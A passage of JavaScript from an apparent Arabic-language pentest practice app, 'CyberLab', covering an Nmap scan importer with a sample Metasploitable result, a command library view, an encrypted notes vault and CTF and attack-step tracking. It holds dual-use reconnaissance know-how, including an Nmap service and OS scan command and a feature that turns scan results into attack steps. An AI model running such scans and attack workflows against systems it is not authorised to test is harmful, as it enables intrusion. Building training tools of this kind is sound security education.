    return 'اللاب رد بخطأ (' + status + ')' + (err ? ': ' + err : '');
  }
  function readLinkInputs() {
    if ($('linkHost')) state.settings.link.host = $('linkHost').value.trim();
    if ($('linkToken')) linkTokenMemory = $('linkToken').value.trim();
    state.settings.link.token = '';
    if ($('linkTarget')) state.settings.link.target = $('linkTarget').value.trim();
    if ($('linkProfile')) state.settings.link.profile = $('linkProfile').value;
    save();
  }
  function linkCardHtml() {
    var link = state.settings.link;
    var busy = ui.linkBusy;
    return '<div class="card glass"><h3>🔗 ربط اللاب (مباشرة على الواي فاي)</h3>' +
      '<p class="muted" style="line-height:1.7">شغّل أداة <span class="mono" dir="ltr">cyberlab_link.py</span> على اللاب ' +
      '(نفس الواي فاي بتاع الفون)، وحط عنوان اللاب وكود الربط اللي هيظهروا عندك، ' +
      'وبعدين افحص من هنا على طول والنتيجة هتتحلّل لوحدها.</p>' +
      '<div class="field"><label for="linkHost">عنوان اللاب</label>' +
      '<input id="linkHost" dir="ltr" style="text-align:left" placeholder="192.168.1.20:8765" value="' +
        esc(link.host) + '"></div>' +
      '<div class="field"><label for="linkToken">كود الربط</label>' +
      '<input id="linkToken" type="password" autocomplete="off" dir="ltr" style="text-align:left" placeholder="32-character code" value="' +
        esc(linkTokenMemory) + '"></div>' +
      '<div class="field"><label for="linkTarget">الهدف (IP أو شبكة اللاب بتاعتك)</label>' +
      '<input id="linkTarget" dir="ltr" style="text-align:left" placeholder="192.168.56.101" value="' +
        esc(link.target) + '"></div>' +
      '<div class="field"><label for="linkProfile">نوع الفحص</label>' +
      '<select id="linkProfile">' +
        '<option value="quick"' + (link.profile === 'quick' ? ' selected' : '') + '>سريع — أهم 100 بورت + الخدمات</option>' +
        '<option value="full"' + (link.profile === 'full' ? ' selected' : '') + '>كامل — خدمات + نظام التشغيل</option>' +
        '<option value="ping"' + (link.profile === 'ping' ? ' selected' : '') + '>اكتشاف أجهزة بس</option>' +
      '</select></div>' +
      '<div class="stack">' +
        '<button type="button" class="btn btn-primary btn-block" data-action="link-scan"' +
          (busy ? ' disabled' : '') + '>' +
          (busy ? '⏳ اللاب بيفحص دلوقت…' : 'افحص من اللاب دلوقت') + '</button>' +
        '<button type="button" class="btn btn-block" data-action="link-test"' +
          (busy ? ' disabled' : '') + '>اختبر الاتصال باللاب</button>' +
        '<button type="button" class="btn btn-block" data-action="link-last"' +
          (busy ? ' disabled' : '') + '>هات آخر فحص من اللاب</button>' +
      '</div>' +
      '<p class="muted" style="margin-top:12px">الربط على الشبكة المحلية الخاصة بس، والكود بيقعد في الذاكرة ومش بيتحفظ، ' +
      'وافحص بس أجهزة وشبكات بتاعتك أو مصرح لك رسميًا تختبرها.</p></div>';
  }

  function renderScan() {
    var hostsHtml = '';
    if (ui.scanHosts) {
      hostsHtml = ui.scanHosts.map(function (host, idx) {
        var assessed = L.assessServices(host.services);
        return '<div class="card glass"><h3><span class="mono" dir="ltr">' + esc(host.ip) + '</span>' +
          (host.hostname ? ' · ' + esc(host.hostname) : '') + '</h3>' +
          '<p class="muted">' + (host.os ? esc(host.os) + ' · ' : '') +
          host.services.length + ' خدمة مفتوحة · مخاطر ' + L.riskScore(host.services) + '/100</p>' +
          assessed.map(function (s) {
            return '<div class="svc-row"><div class="svc-port">' + s.port + '/' + esc(s.protocol) + '</div>' +
              '<div style="flex:1;min-width:0"><strong>' + esc(s.service) + '</strong> ' + riskBadge(s.level) +
              (s.version ? '<div class="muted" dir="ltr" style="text-align:left">' + esc(s.version) + '</div>' : '') +
              '<div class="muted">' + esc(s.why) + '</div></div></div>';
          }).join('') +
          '<button type="button" class="btn btn-primary btn-block" data-action="host-to-machine" data-host="' +
          idx + '" style="margin-top:12px">حوّله لماشين في اللاب بخطوات هجوم جاهزة</button></div>';
      }).join('');
    }
    $('view-scan').innerHTML = linkCardHtml() +
      '<div class="card glass"><h3>فحص الشبكة يدوي (NetScope)</h3>' +
      '<p class="muted" style="line-height:1.7">على اللاب شغّل Nmap على شبكتك أو ماشين اللاب بتاعتك وطلّع النتيجة XML، ' +
      'وبعدين الصقها أو ارفعها هنا. البرنامج هيحلّل الخدمات والمخاطر ويحوّل كل جهاز لماشين بخطوات جاهزة.</p>' +
      cmdHtml('nmap -sV -O -oX scan.xml 192.168.56.0/24', '') +
      '<div class="field" style="margin-top:14px"><label for="scanXml">نتيجة الفحص XML</label>' +
      '<textarea id="scanXml" class="code-input" placeholder="الصق محتوى scan.xml هنا…"></textarea></div>' +
      '<div class="stack">' +
        '<button type="button" class="btn btn-primary btn-block" data-action="analyze-scan">حلّل النتيجة</button>' +
        '<button type="button" class="btn btn-block" data-action="upload-scan">ارفع ملف scan.xml</button>' +
        '<button type="button" class="btn btn-block" data-action="sample-scan">جرّب بنتيجة جاهزة (Metasploitable)</button>' +
      '</div>' +
      '<p class="muted" style="margin-top:12px">افحص بس أجهزة وشبكات بتاعتك أو مصرح لك رسميًا تختبرها.</p></div>' +
      hostsHtml;
  }
  var SAMPLE_XML = '<?xml version="1.0"?>\n<nmaprun scanner="nmap">\n' +
    '<host><status state="up"/><address addr="192.168.56.101" addrtype="ipv4"/>' +
    '<hostnames><hostname name="metasploitable" type="PTR"/></hostnames><ports>' +
    '<port protocol="tcp" portid="21"><state state="open"/><service name="ftp" product="vsftpd" version="2.3.4"/></port>' +
    '<port protocol="tcp" portid="22"><state state="open"/><service name="ssh" product="OpenSSH" version="4.7p1 Debian"/></port>' +
    '<port protocol="tcp" portid="23"><state state="open"/><service name="telnet" product="Linux telnetd"/></port>' +
    '<port protocol="tcp" portid="80"><state state="open"/><service name="http" product="Apache httpd" version="2.2.8"/></port>' +
    '<port protocol="tcp" portid="139"><state state="open"/><service name="netbios-ssn" product="Samba smbd" version="3.0.20"/></port>' +
    '<port protocol="tcp" portid="445"><state state="open"/><service name="netbios-ssn" product="Samba smbd" version="3.0.20"/></port>' +
    '<port protocol="tcp" portid="3306"><state state="open"/><service name="mysql" product="MySQL" version="5.0.51a"/></port>' +
    '<port protocol="tcp" portid="5900"><state state="open"/><service name="vnc" product="VNC" version="protocol 3.3"/></port>' +
    '</ports><os><osmatch name="Linux 2.6.X"/></os></host>\n</nmaprun>';
  function analyzeScan(xml) {
    var parsed = L.parseNmapXml(xml);
    if (!parsed.ok) {
      toast(parsed.error === 'no-hosts'
        ? 'النتيجة مفيهاش أجهزة شغالة، اتأكد من الفحص'
        : 'ده مش ملف Nmap XML صالح، طلّعه بـ -oX');
      return;
    }
    ui.scanHosts = parsed.hosts;
    renderScan();
    toast('اتحللت النتيجة: ' + parsed.hosts.length + ' جهاز');
  }

  /* ---------- commands library ---------- */
  function renderCommands() {
    var allCommands = L.searchCommands(ui.cmdSearch);
    var list = allCommands.slice(0, ui.cmdLimit || 60);
    var machineOptions = '<option value="">من غير ماشين (TARGET_IP)</option>' +
      state.machines.map(function (m) {
        return '<option value="' + esc(m.id) + '"' + (ui.cmdMachine === m.id ? ' selected' : '') + '>' +
          esc(m.name) + ' · ' + esc(m.ip) + '</option>';
      }).join('');
    var selected = machineById(ui.cmdMachine);
    var ip = selected ? selected.ip : '';
    var lastCat = null;
    var html = list.map(function (c) {
      var head = '';
      if (c.cat !== lastCat) { head = '<h3 style="margin:18px 0 10px">' + esc(c.cat) + '</h3>'; lastCat = c.cat; }
      return head + '<div class="card glass cmd-card" style="margin-bottom:10px">' +
        '<strong>' + esc(c.title) + '</strong>' + cmdHtml(c.cmd, ip) +
        ((c.desc || c.note) ? '<p class="muted" style="margin-top:8px">' + esc(c.desc || c.note) + '</p>' : '') + '</div>';
    }).join('');
    $('view-commands').innerHTML =
      '<label class="search-box"><span aria-hidden="true">⌕</span>' +
      '<input id="cmdSearch" type="search" placeholder="ابحث عن أمر أو أداة…" value="' +
      esc(ui.cmdSearch) + '" aria-label="بحث في الأوامر"></label>' +
      '<div class="field"><label for="cmdMachine">حط IP ماشين في الأوامر</label>' +
      '<select id="cmdMachine">' + machineOptions + '</select></div>' +
      (html || '<div class="card glass empty">مفيش أوامر مطابقة.</div>') +
      (allCommands.length > list.length
        ? '<button type="button" class="btn btn-block" data-action="cmd-more">' +
          'عرض أوامر أكتر (' + list.length + '/' + allCommands.length +
          ')</button>' : '');
    var search = $('cmdSearch');
    var runCmdSearch = debounce(function () {
      var pos = search.selectionStart;
      renderCommands(); translateActive();
      var again = $('cmdSearch');
      again.focus();
      try { again.setSelectionRange(pos, pos); } catch (e) {}
    }, 140);
    search.addEventListener('input', function () {
      ui.cmdSearch = search.value;
      ui.cmdLimit = 60;
      runCmdSearch();
    });
    $('cmdMachine').addEventListener('change', function (e) {
      ui.cmdMachine = e.target.value;
      ui.cmdLimit = 60;
      renderCommands(); translateActive();
    });
  }

  /* ---------- vault ---------- */
  function lockVault(silent) {
    vaultSession.password = null;
    vaultSession.notes = null;
    clearTimeout(vaultSession.timer);
    if (ui.view === 'vault') renderVault(); translateActive();
    if (!silent) toast('الخزنة اتقفلت');
  }
  function armVaultTimer() {
    clearTimeout(vaultSession.timer);
    vaultSession.timer = setTimeout(function () { lockVault(); }, 3 * 60 * 1000);
  }
  document.addEventListener('visibilitychange', function () {
    if (document.hidden && vaultSession.password) lockVault(true);
  });

  function renderVault() {
    var box = $('view-vault');
    if (!state.vault.verifier) {
      box.innerHTML =
        '<div class="card glass lock-wrap"><div class="lock-icon">🔐</div>' +
        '<h2>اعمل خزنتك المشفرة</h2>' +
        '<p class="muted" style="line-height:1.7">ملاحظاتك وتقاريرك هتتشفر بـAES-256 وكلمة مرورك بس هي اللي تفتحها. ' +
        'كلمة المرور مش بتتخزن في أي حتة، فلو نسيتها البيانات مش هترجع.</p>' +
        '<div class="field" style="text-align:right"><label for="vaultNewPass">كلمة مرور الخزنة</label>' +
        '<input id="vaultNewPass" type="password" autocomplete="new-password" placeholder="12 حرف على الأقل"></div>' +
        '<div class="field" style="text-align:right"><label for="vaultNewPass2">كررها</label>' +
        '<input id="vaultNewPass2" type="password" autocomplete="new-password"></div>' +
        '<button type="button" class="btn btn-primary btn-block" data-action="vault-create">اعمل الخزنة</button></div>';
      return;
    }
    if (!vaultSession.password) {
      box.innerHTML =
        '<div class="card glass lock-wrap"><div class="lock-icon">🔒</div>' +
        '<h2>الخزنة مقفولة</h2>' +
        '<p class="muted">فيها ' + (state.vault.count || 0) + ' ملاحظة مشفرة.</p>' +
        '<div class="field" style="text-align:right;margin-top:16px"><label for="vaultPass">كلمة المرور</label>' +
        '<input id="vaultPass" type="password" autocomplete="current-password"></div>' +
        '<button type="button" class="btn btn-primary btn-block" data-action="vault-unlock">افتح الخزنة</button>' +
        '<button type="button" class="btn btn-block" data-action="vault-export" style="margin-top:10px">صدّر نسخة مشفرة احتياطية</button></div>';
      return;
    }
    var notes = vaultSession.notes || [];
    box.innerHTML =
      '<div class="card glass"><h3>🔓 الخزنة مفتوحة</h3>' +
      '<p class="muted">هتتقفل لوحدها بعد 3 دقايق أو لو خرجت من التطبيق.</p>' +
      '<div class="task-actions">' +
        '<button type="button" class="btn btn-primary btn-sm" data-action="vault-add-note">+ ملاحظة سرية</button>' +
        '<button type="button" class="btn btn-sm" data-action="vault-export">نسخة مشفرة</button>' +
        '<button type="button" class="btn btn-sm" data-action="vault-lock">اقفل دلوقت</button>' +
      '</div></div>' +
      (notes.length ? notes.map(function (n) {
        return '<article class="task"><div class="task-main">' +
          '<div class="task-title">' + esc(n.title) + '</div>' +
          '<div class="task-notes">' + esc(n.body) + '</div>' +
          '<div class="task-meta"><span class="badge">' + esc(n.date || '') + '</span></div>' +
          '<div class="task-actions">' +
            '<button type="button" class="icon-btn" data-action="vault-copy-note" data-note="' + esc(n.id) + '">نسخ</button>' +
            '<button type="button" class="icon-btn" data-action="vault-delete-note" data-note="' + esc(n.id) + '">حذف</button>' +
          '</div></div></article>';
      }).join('') : '<div class="card glass empty">الخزنة فاضية. ضيف أول ملاحظة سرية، أو احفظ تقرير ماشين جواها.</div>');
  }

  function persistVaultNotes() {
    if (!vaultSession.password) return Promise.resolve();
    var plain = JSON.stringify(vaultSession.notes || []);
    return vaultEncrypt(vaultSession.password, plain).then(function (box) {
      state.vault.notes = [{ id: 'vault-data', data: box }];
      state.vault.count = (vaultSession.notes || []).length;
      save();
    });
  }
  function openVaultWith(password) {
    return vaultDecrypt(password, state.vault.verifier).then(function (text) {
      if (text !== VERIFIER_TEXT) throw new Error('bad-password');
      var stored = state.vault.notes.find(function (n) { return n.id === 'vault-data'; });
      if (!stored) return [];
      return vaultDecrypt(password, stored.data).then(function (plain) {
        return JSON.parse(plain);
      });
    }).then(function (notes) {
      vaultSession.password = password;
      vaultSession.notes = Array.isArray(notes) ? notes : [];
      armVaultTimer();
      renderVault(); translateActive();
      toast('الخزنة اتفتحت');
      /* Re-encrypt verifier + notes at the stronger KDF once. */
      var stored = state.vault.notes.find(function (n) {
        return n.id === 'vault-data';
      });
      if (vaultIterations(state.vault.verifier) < VAULT_KDF_ITERATIONS ||
          (stored && vaultIterations(stored.data) <
            VAULT_KDF_ITERATIONS)) {
        vaultEncrypt(password, VERIFIER_TEXT).then(function (verifier) {
          state.vault.verifier = verifier;
          return persistVaultNotes();
        }).then(function () { save(); }).catch(function () {
          /* Old box still works; migration retries next unlock. */
        });
      }
    });
  }

  /* ---------- settings ---------- */
  function renderAchievements() {
    $('view-achievements').innerHTML = achievementsHtml();
  }
  function renderSettings() {
    var p = state.profile;
    var initial = (p.name || '؟').trim().charAt(0) || '؟';
    var webVersion = (window.AndroidBridge && window.AndroidBridge.getWebVersion)
      ? window.AndroidBridge.getWebVersion() : '1.5.0';
    $('view-settings').innerHTML =
      '<div class="card glass hero"><div class="hero-text">' +
        '<h3>🧑‍💻 رفاعي</h3>' +
        '<p class="muted">البرنامج ده اتعمل وبيتطوّر مع رفاعي. كلّمه في الشات ' +
        'وقولّه يضيف أو يعدّل، والتحديث هيوصلك هنا لوحده من غير ما ' +
        'تثبّت حاجة من جديد.</p>' +
        '<p class="muted">نسخة الواجهة الحالية: <span class="mono" dir="ltr">' +
          esc(webVersion) + '</span></p>' +
        '<button type="button" class="btn btn-primary" data-action="check-updates" ' +
          'style="margin-top:10px">شيّك على تحديثات رفاعي</button>' +
      '</div></div>' +
      '<div class="card glass contact-card"><h3>تواصل مع إبراهيم</h3>' +
        '<p class="muted">لو محتاج مساعدة في CyberLab أو عندك اقتراح، كلمني واتساب أو ابعتلي إيميل.</p>' +
        contactButtonsHtml('contact-actions-settings') +
      '</div>' + accountCardHtml() +
      '<div class="card glass"><h3>🌐 اللغة</h3>' +
        '<p class="muted">اختار لغة الواجهة. محتوى الماشينز التعليمي بالعربي.</p>' +
        '<div class="task-actions">' +
        '<button type="button" class="btn' + (currentLang() === 'ar' ? ' btn-primary' : '') +
          '" data-action="set-lang" data-lang="ar">العربية</button>' +
        '<button type="button" class="btn' + (currentLang() === 'en' ? ' btn-primary' : '') +
          '" data-action="set-lang" data-lang="en">English</button>' +
        '</div></div>' +
      '<div class="card glass"><div class="profile-head"><div class="avatar">' + esc(initial) + '</div>' +
        '<div><strong>' + esc(p.name || 'من غير اسم') + '</strong>' +
        (p.title ? '<div class="muted">' + esc(p.title) + '</div>' : '') +
        (p.bio ? '<div class="muted">' + esc(p.bio) + '</div>' : '') + '</div></div>' +
        '<div class="field"><label for="profileName">الاسم (بيظهر في التقارير)</label><input id="profileName" type="text" value="' + esc(p.name) + '"></div>' +
        '<div class="field"><label for="profileTitle">الـTitle</label><input id="profileTitle" type="text" value="' + esc(p.title) + '"></div>' +
        '<div class="field"><label for="profileBio">الـBio</label><textarea id="profileBio">' + esc(p.bio) + '</textarea></div>' +
        '<button type="button" class="btn btn-primary btn-block" data-action="save-profile">احفظ البروفايل</button></div>' +
      '<div class="card glass"><h3>ثيمات السايبر والجرافيك</h3>' +
        '<p class="muted" style="margin-bottom:12px">اختار ثيم سايبر على ذوقك، والجرافيك يدوي Low / Balanced / High بس — مفيش Auto. نفس المشهد في كل مستوى، وعلى Low أهدى وأخف عشان الفون ما يسخنش.</p>' +
        '<div class="theme-picker">' + THEMES.map(function (t) {
          return '<button type="button" class="theme-swatch swatch-' + t.id +
            (state.settings.theme === t.id ? ' active' : '') +
            '" data-action="theme" data-theme="' + t.id + '">' +
            '<span class="theme-preview" aria-hidden="true">&gt;_</span>' +
            '<span class="theme-name">' + t.label + '</span>' +
            '<span class="theme-desc">' + t.desc + '</span></button>';
        }).join('') + '</div>' +
        '<div class="radio-row" style="margin-top:14px">' +
          [{ id: 'low', label: 'Low', sub: 'أخف وأهدى' },
           { id: 'balanced', label: 'Balanced', sub: 'متوازن' },
           { id: 'high', label: 'High', sub: 'حركة كاملة' }].map(function (g) {
            return '<button type="button" class="radio-card' +
              (state.settings.graphics === g.id ? ' active' : '') +
              '" data-action="graphics" data-graphics="' + g.id + '">' + g.label +
              '<br><span class="muted">' + g.sub + '</span></button>';
          }).join('') +
        '</div></div>' +
      '<div class="card glass"><h3>بياناتك على الفون ده</h3>' +
        '<p class="muted" style="margin-bottom:12px">الماشينز وخطواتك محفوظة محليًا، وملاحظات الخزنة مشفرة. النسخة الاحتياطية فيها التقدم بس، من غير الخزنة أو الأسرار.</p>' +
        '<div class="stack">' +
          '<button type="button" class="btn btn-block" data-action="export">تصدير نسخة تقدم JSON</button>' +
          '<button type="button" class="btn btn-block" data-action="import">استيراد ودمج نسخة تقدم</button>' +
          '<button type="button" class="btn btn-danger btn-block" data-action="reset">Reset كل البيانات</button>' +
        '</div></div>' +
      '<div class="card glass"><h3>عن CyberLab</h3>' +
        '<p class="muted" style="line-height:1.7">لاب + فحص شبكة + خزنة مشفرة في برنامج واحد، بيشتغل أوفلاين. ' +
        'الفحص هنا بيحلّل نتيجة Nmap اللي تطلعها من اللاب، والفحص المباشر من اللاب هييجي في مرحلة جاية. ' +
        'استخدمه بس على أجهزة وشبكات بتاعتك أو مصرح لك تختبرها.</p>' +
        '<p class="muted" style="margin-top:10px">CyberLab Phone v1.4</p></div>';
  }

  function renderView() {
    applyLanguage();
    ({ dashboard: renderDashboard, machines: renderMachines, machine: renderMachine,
       scan: renderScan, commands: renderCommands, vault: renderVault,
       achievements: renderAchievements, profile: renderProfile,
       leaderboard: renderLeaderboard,
       settings: renderSettings })[ui.view]();
    renderNav();
    translateActive();
  }

  /* ---------- modals ---------- */
  function openModal(html) {
    $('modalBox').innerHTML = html;
    translateDom($('modalBox'));
    $('modalBackdrop').classList.remove('hidden');
  }
  function closeModal() {
    $('modalBackdrop').classList.add('hidden');
    $('modalBox').innerHTML = '';
  }
  $('modalBackdrop').addEventListener('click', function (e) {
    if (e.target === $('modalBackdrop')) closeModal();
  });

  function serviceRowHtml(svc) {
    svc = svc || { port: '', service: '', version: '' };
    return '<div class="editor-row svc-edit-row"><div class="row-fields">' +
      '<div class="form-row">' +
      '<input type="number" class="svc-port-in" placeholder="البورت" value="' + esc(svc.port) + '">' +
      '<input type="text" class="svc-name-in" placeholder="الخدمة، مثال ftp" value="' + esc(svc.service) + '">' +
      '</div>' +
      '<input type="text" class="svc-version-in" placeholder="الإصدار، مثال vsftpd 2.3.4" value="' + esc(svc.version) + '">' +
      '</div>' +
      '<button type="button" class="icon-btn" data-action="remove-row" aria-label="شيل الخدمة">✕</button></div>';
  }
  function openMachineModal(machine) {
    var isNew = !machine;
    machine = machine || { name: '', ip: '', os: '', difficulty: 'متوسطة', status: 'todo',
      notes: '', services: [] };
    openModal(
      '<h2>' + (isNew ? 'ماشين جديدة' : 'تعديل الماشين') + '</h2>' +
      '<div class="field"><label for="mName">اسم الماشين *</label>' +
      '<input id="mName" type="text" value="' + esc(machine.name) + '" placeholder="مثال: Metasploitable 2"></div>' +
      '<div class="form-row">' +
        '<div class="field"><label for="mIp">الـIP</label><input id="mIp" type="text" dir="ltr" value="' + esc(machine.ip) + '" placeholder="192.168.56.101"></div>' +
        '<div class="field"><label for="mOs">نظام التشغيل</label><input id="mOs" type="text" value="' + esc(machine.os) + '" placeholder="Linux"></div>' +
      '</div>' +
      '<div class="form-row">' +
        '<div class="field"><label for="mDiff">الصعوبة</label><select id="mDiff">' +
          DIFFS.map(function (d) {
            return '<option value="' + d + '"' + (machine.difficulty === d ? ' selected' : '') + '>' + d + '</option>';
          }).join('') + '</select></div>' +
        '<div class="field"><label for="mStatus">الحالة</label><select id="mStatus">' +
          Object.keys(STATUSES).map(function (k) {
            return '<option value="' + k + '"' + (machine.status === k ? ' selected' : '') + '>' + STATUSES[k] + '</option>';
          }).join('') + '</select></div>' +
      '</div>' +
      '<div class="field"><label>الخدمات المفتوحة</label>' +
        '<div id="svcRows">' + machine.services.map(serviceRowHtml).join('') + '</div>' +
        '<button type="button" class="btn btn-sm" data-action="add-svc-row">+ خدمة</button>' +
        '<p class="muted" style="margin-top:8px">أو استورد نتيجة Nmap من قسم الفحص وهي هتملى الخدمات لوحدها.</p></div>' +
      '<div class="field"><label for="mNotes">ملاحظات</label>' +
      '<textarea id="mNotes">' + esc(machine.notes) + '</textarea></div>' +
      '<p class="field-error hidden" id="machineFormError"></p>' +
      '<div class="modal-actions">' +
        '<button type="button" class="btn btn-primary" data-action="save-machine" data-machine="' + (machine.id || '') + '">احفظ</button>' +
        '<button type="button" class="btn" data-action="close-modal">إلغاء</button>' +
      '</div>');
    setTimeout(function () { var el = $('mName'); if (el) el.focus(); }, 60);
  }
  function saveMachineFromModal(existingId) {
    var name = $('mName').value.trim();
    if (!name) {
      var err = $('machineFormError');
      err.textContent = 'اكتب اسم الماشين الأول.';
      err.classList.remove('hidden');
      return;
    }
    var services = Array.prototype.map.call(document.querySelectorAll('.svc-edit-row'), function (row) {
      return { port: Number(row.querySelector('.svc-port-in').value) || 0, protocol: 'tcp',
        service: row.querySelector('.svc-name-in').value.trim(),
        version: row.querySelector('.svc-version-in').value.trim() };
    }).filter(function (s) { return s.port > 0 && s.service; });
    var data = { name: name, ip: $('mIp').value.trim(), os: $('mOs').value.trim(),
      difficulty: $('mDiff').value, status: $('mStatus').value,
      notes: $('mNotes').value.trim(), services: services };
    var old = existingId ? machineById(existingId) : null;
    if (old) {
      Object.assign(old, data);
      toast('اتحفظت الماشين');
    } else {
      var machine = Object.assign({ id: uid(), createdAt: Date.now(),
        steps: stepsFromPlaybooks(services) }, data);
      state.machines.push(machine);
      ui.machineId = machine.id;
      toast('اتضافت الماشين بخطوات هجوم جاهزة');
    }
    save(); closeModal();
    if (!old) go('machine'); else renderView();
  }

  function openReportModal(machine) {
    var report = trText(L.buildReport(machine, state.profile.name, today()));
    openModal(
      '<h2>' + esc(trText('تقرير: ' + machine.name)) + '</h2>' +
      '<div class="report-box" id="reportBox">' + esc(report) + '</div>' +
      '<div class="stack" style="margin-top:14px">' +
        '<button type="button" class="btn btn-primary btn-block" data-action="report-download" data-machine="' + esc(machine.id) + '">نزّل التقرير Markdown</button>' +
        '<button type="button" class="btn btn-block" data-action="report-copy" data-machine="' + esc(machine.id) + '">انسخ التقرير</button>' +
        '<button type="button" class="btn btn-block" data-action="report-to-vault" data-machine="' + esc(machine.id) + '">احفظه في الخزنة المشفرة</button>' +
        '<button type="button" class="btn btn-block" data-action="close-modal">إغلاق</button>' +
      '</div>');
  }

  /* ---------- export / import / reset ---------- */
  function exportData() {
    downloadText('cyberlab-progress-backup-' + today() + '.json',
      JSON.stringify(L.buildBackup(state), null, 2), 'application/json');
    toast(acct('Progress backup downloaded (no VaultX or secrets)',
      'نزّلت نسخة التقدم (من غير الخزنة أو الأسرار)'));
  }
  var importMode = 'backup';
  $('importFile').addEventListener('change', function (e) {
    var file = e.target.files[0];
    e.target.value = '';
    if (!file) return;
    if (file.size > (importMode === 'scan' ? 10000000 : 5000000)) {
      toast(acct('This file is too large to import safely.',
        'الملف ده كبير قوي على الاستيراد الآمن.'));
      return;
    }
    var reader = new FileReader();
    reader.onload = function () {
      var text = String(reader.result || '');
      if (importMode === 'scan') { analyzeScan(text); return; }
      try {
        var incoming = L.parseBackup(JSON.parse(text));
        if (!incoming) {
          toast(acct('This file is not a valid CyberLab progress backup',
            'الملف ده مش نسخة تقدم CyberLab صالحة'));
          return;
        }
        if (!confirm(acct(
          'Import will safely merge this backup with your current progress. Done steps are never lost, and VaultX/secrets in old files are ignored. Continue?',
          'الاستيراد هيدمج النسخة دي بأمان مع تقدمك الحالي. الخطوات الخلصانة مش هتضيع، وأي خزنة أو أسرار في ملفات قديمة هتتجاهل. أكمل؟'))) return;
        downloadText('cyberlab-before-import-' + today() + '.json',
          JSON.stringify(L.buildBackup(state), null, 2), 'application/json');
        var merged = L.mergeProgressData(
          L.buildProgressData(state, authMeta.localUpdatedAt ||
            new Date().toISOString()), incoming, new Date().toISOString());
        applyProgress(merged);
        authMeta.localUpdatedAt = new Date().toISOString();
        save(); go('dashboard');
        toast(acct('Backup merged safely', 'النسخة اتدمجت بأمان'));
      } catch (err) { toast(acct('Could not read this backup file', 'مش قادر أقرا ملف النسخة ده')); }
    };
    reader.readAsText(file);
  });

  /* ---------- global actions ---------- */
  document.addEventListener('click', function (e) {
    var btn = e.target.closest('[data-action]');
    if (!btn) return;
    var action = btn.dataset.action;
    var machine = btn.dataset.machine ? machineById(btn.dataset.machine) : null;
    var current = machineById(ui.machineId);

    switch (action) {
      case 'nav': go(btn.dataset.view); break;
      case 'copy-cmd': copyText(btn.dataset.cmd); break;
      case 'add-machine': openMachineModal(null); break;
      case 'edit-machine': if (machine) openMachineModal(machine); break;
      case 'save-machine': saveMachineFromModal(btn.dataset.machine || null); break;
      case 'close-modal': closeModal(); break;
      case 'add-svc-row': $('svcRows').insertAdjacentHTML('beforeend', serviceRowHtml()); break;
      case 'remove-row': btn.closest('.editor-row').remove(); break;
      case 'move-machine': {
        var idx = state.machines.findIndex(function (m) {
          return m.id === btn.dataset.machine;
        });
        var target = idx + parseInt(btn.dataset.dir, 10);
        if (idx !== -1 && target >= 0 && target < state.machines.length) {
          var tmp = state.machines[idx];
          state.machines[idx] = state.machines[target];
          state.machines[target] = tmp;
          save();
          renderView();
          toast('اتحفظ ترتيب الماشينز');
        }
        break;
      }
      case 'open-machine': ui.machineId = btn.dataset.machine; ui.stepSearch = ''; go('machine'); break;
      case 'cmd-more': ui.cmdLimit = (ui.cmdLimit || 60) + 80; renderCommands(); translateActive(); break;
      case 'delete-machine': {
        if (!machine) break;
        var idx = state.machines.indexOf(machine);
        var removed = machine;
        state.machines = state.machines.filter(function (m) { return m.id !== machine.id; });
        save(); renderView();
        toastAction('اتحذفت ماشين «' + removed.name + '»', 'تراجع', function () {
          state.machines.splice(Math.min(idx, state.machines.length), 0, removed);
          save(); renderView(); toast('رجعت الماشين');
        });
        break;
      }
      case 'toggle-section': {
        var sec = btn.dataset.section;
        ui.collapsedSections[sec] = !ui.collapsedSections[sec];
        renderMachine(); translateActive();
        break;
      }
      case 'tool-transform': {
        var input = $('toolInput'), output = $('toolOutput');
        try {
          output.value = toolTransform(btn.dataset.tool, input.value);
        } catch (err) {
          output.value = '';
          toast('النص ده مش صالح للعملية دي، اتأكد من صيغته');
        }
        break;
      }
      case 'tool-copy-output':
        copyText($('toolOutput').value, 'اتنسخت النتيجة');
        break;
      case 'tool-identify-hash':
        $('hashResult').textContent = identifyHash($('hashInput').value);
        break;
      case 'tool-pass-strength': {
        var result = passwordStrength($('passInput').value);
        $('passMeter').style.width = result.score + '%';
        $('passResult').textContent = result.label;
        break;
      }
      case 'tool-gen-pass': {
        var len = parseInt($('genLength').value, 10) || 16;
        var chars = 'abcdefghjkmnpqrstuvwxyzABCDEFGHJKMNPQRSTUVWXYZ23456789!@#$%^&*';
        var pass = '';
        var rand = new Uint32Array(len);
        (window.crypto || {}).getRandomValues
          ? window.crypto.getRandomValues(rand)
          : rand.forEach(function (_, i) { rand[i] = Math.floor(Math.random() * 4294967296); });
        for (var i = 0; i < len; i++) pass += chars[rand[i] % chars.length];
        $('genOutput').value = pass;
        break;
      }
      case 'tool-copy-gen':
        copyText($('genOutput').value, 'اتنسخت كلمة المرور');
        break;
      case 'ctf-hint': {
        var cid = btn.dataset.challenge;
        ui.ctfHints[cid] = !ui.ctfHints[cid];
        renderMachine(); translateActive();
        break;
      }
      case 'submit-flag': {
        var chId = btn.dataset.challenge;
        var challenge = L.CTF_CHALLENGES.filter(function (c) {
          return c.id === chId;
        })[0];
        var input = $('flag-' + chId);
        if (challenge && input && L.hashFlag(input.value) === challenge.flagHash) {
          if (state.settings.ctfSolved.indexOf(chId) === -1) {
            state.settings.ctfSolved.push(chId);
            save();
          }
          toast('صح يا بطل 🎉 +' + challenge.points + ' نقطة');
          renderMachine(); translateActive();
        } else {
          toast('العلم ده مش صح، جرّب تاني أو افتح التلميح');
        }
        break;
      }
      case 'toggle-guide':
        ui.guideOpen = !ui.guideOpen;
        renderMachine(); translateActive();
        break;
      case 'toggle-step': {
        if (!current) break;
        var step = current.steps.find(function (s) { return s.id === btn.dataset.step; });
        if (!step) break;
        step.done = !step.done;
        var prog = L.machineProgress(current);
        if (prog.total && prog.done === prog.total) current.status = 'rooted';
        else if (prog.done > 0 && current.status === 'todo') current.status = 'doing';
        save();
        btn.classList.toggle('checked', step.done);
        btn.textContent = step.done ? '✓' : '';
        var row = btn.closest('[data-step-row]');
        if (row) row.classList.toggle('done', step.done);
        var bar = document.querySelector('[data-machine-progress-bar]');
        if (bar) bar.style.width = prog.percent + '%';
        var ptext = document.querySelector('[data-machine-progress-text]');
        if (ptext) {
          ptext.textContent = currentLang() === 'en'
            ? 'Done ' + prog.done + ' of ' + prog.total + ' steps (' + prog.percent + '%)'
            : 'خلصت ' + prog.done + ' من ' + prog.total + ' خطوة (' + prog.percent + '%)';
        }
        var secDone = current.steps.filter(function (x) {
          return x.playbook === step.playbook && x.done;
        }).length;
